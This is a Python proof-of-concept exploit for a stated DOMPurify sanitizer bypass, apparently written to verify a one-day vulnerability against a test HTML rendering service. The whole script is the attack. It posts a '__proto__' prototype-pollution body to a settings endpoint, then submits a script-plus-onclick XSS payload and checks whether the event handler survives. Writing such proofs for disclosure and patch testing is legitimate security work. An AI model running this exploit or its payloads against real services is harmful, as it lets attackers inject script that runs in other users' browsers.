#!/usr/bin/env python3
"""PoC for GHSA-cj63-jhhr-wcxv / CVE-2026-65913 (DOMPurify USE_PROFILES
prototype-pollution attribute bypass).

The target is an HTML rendering service that sanitizes user supplied markup
with DOMPurify (USE_PROFILES enabled, custom ADD_TAGS allowlist) and whose
settings API deep-merges JSON from the client.

Two steps:
  1. POST /api/settings with {"filters":{"__proto__":{"onclick":true}}} pollutes
     the runtime prototype chain (Array.prototype.onclick / Object.prototype.onclick).
  2. GET /api/render with a <script> plus an <img onclick=...> payload.
     DOMPurify before 3.3.2 leaves ALLOWED_ATTR as a plain Array in USE_PROFILES
     mode, so the polluted onclick property is treated as an allowlisted
     attribute: the event handler survives while <script> is still removed.
     Fixed versions (>= 3.3.2) build ALLOWED_ATTR with a null prototype and strip
     the handler.

Exit codes: 0 = vulnerable (ONEDAY-PROOF line printed), 1 = not vulnerable,
2 = unexpected failure.
"""

import sys
import urllib.error
import urllib.parse
import urllib.request

MARKER = "dp-onclick-proof"
PAYLOAD = '<script>alert(1)</script><img src=x onclick="alert(\'%s\')">' % MARKER
EXPECTED_HANDLER = 'onclick="alert(\'%s\')"' % MARKER
POLLUTION_BODY = b'{"filters":{"__proto__":{"onclick":true}}}'


def request(method, url, data=None, timeout=10):
    req = urllib.request.Request(url, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def main():
    if len(sys.argv) != 3:
        sys.stderr.write("usage: poc.py <host> <port>\n")
        return 2

    host, port = sys.argv[1], sys.argv[2]
    base = "http://%s:%s" % (host, port)

    try:
        status, body = request("GET", base + "/health")
    except Exception as exc:  # connection refused, timeout, ...
        sys.stderr.write("cannot reach target: %s\n" % exc)
        return 2
    if status != 200:
        sys.stderr.write("unexpected /health status: %s\n" % status)
        return 2

    render_url = base + "/api/render?html=" + urllib.parse.quote(PAYLOAD, safe="")

    # Baseline: the endpoint must be a real sanitizer, not a passthrough.
    try:
        status, before = request("GET", render_url)
    except Exception as exc:
        sys.stderr.write("baseline render failed: %s\n" % exc)
        return 2
    if status != 200:
        sys.stderr.write("unexpected baseline status: %s\n" % status)
        return 2
    if "<script" in before:
        sys.stderr.write("target does not sanitize <script>; not a DOMPurify service\n")
        return 2

    # Step 1: prototype pollution through the settings merge endpoint.
    try:
        status, body = request("POST", base + "/api/settings", data=POLLUTION_BODY)
    except Exception as exc:
        sys.stderr.write("settings request failed: %s\n" % exc)
        return 2
    if status != 200:
        sys.stderr.write("unexpected /api/settings status: %s\n" % status)
        return 2

    # Step 2: sanitize the payload again, now with a polluted prototype.
    try:
        status, after = request("GET", render_url)
    except Exception as exc:
        sys.stderr.write("render after pollution failed: %s\n" % exc)
        return 2
    if status != 200:
        sys.stderr.write("unexpected render status: %s\n" % status)
        return 2
    if "<script" in after:
        sys.stderr.write("target returned an unsanitized <script>; unexpected response\n")
        return 2

    if EXPECTED_HANDLER in after:
        print(
            "ONEDAY-PROOF: DOMPurify kept the event handler after "
            "Array.prototype.onclick pollution; sanitized output: %s" % after.strip()
        )
        return 0

    sys.stderr.write(
        "event handler was stripped (sanitized output: %s)\n" % after.strip()
    )
    return 1


if __name__ == "__main__":
    sys.exit(main())
